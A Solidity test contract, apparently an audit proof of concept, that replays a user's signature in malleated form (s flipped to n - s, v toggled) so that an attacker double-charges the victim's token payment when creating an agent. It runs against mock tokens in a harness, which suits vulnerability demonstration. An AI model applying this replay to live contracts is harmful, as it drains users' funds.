// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9017_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        address alice = vm.addr(0xA11CE);
        address attacker = address(0xBEEF);
        _victim(alice);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _setup(alice);

        (bytes memory sig, ) = generateSignature(projectId, "proposal", "https://server");

        // legitimate relayer submission
        blueprint.createAgentWithTokenWithSig(
            projectId, "proposal", dummyAddress, "https://server", address(mockToken), sig
        );
        uint256 balAfterFirst = mockToken.balanceOf(alice);

        bytes memory sig2 = _malleate(sig);

        // attacker replays with malleable twin
        bool ok;
        vm.startPrank(attacker);
        try blueprint.createAgentWithTokenWithSig(
            projectId, "proposal", dummyAddress, "https://server", address(mockToken), sig2
        ) {
            ok = true;
        } catch {
            ok = false;
        }
        vm.stopPrank();

        assertTrue(ok, "malleable replay failed");
        uint256 balAfterSecond = mockToken.balanceOf(alice);
        assertEq(balAfterFirst - balAfterSecond, 10e18, "double charge did not occur");
    }

    function _setup(address alice) private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 10e18);
        mockToken.mint(alice, 1000e18);
        vm.prank(alice);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _malleate(bytes memory sig) private pure returns (bytes memory) {
        bytes32 r;
        bytes32 s;
        uint8 v;
        assembly {
            r := mload(add(sig, 32))
            s := mload(add(sig, 64))
            v := byte(0, mload(add(sig, 96)))
        }
        bytes32 n = 0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEBAAEDCE6AF48A03BBFD25E8CD0364141;
        bytes32 s2 = n - s;
        uint8 v2 = v == 27 ? 28 : 27;
        return abi.encodePacked(r, s2, v2);
    }
}
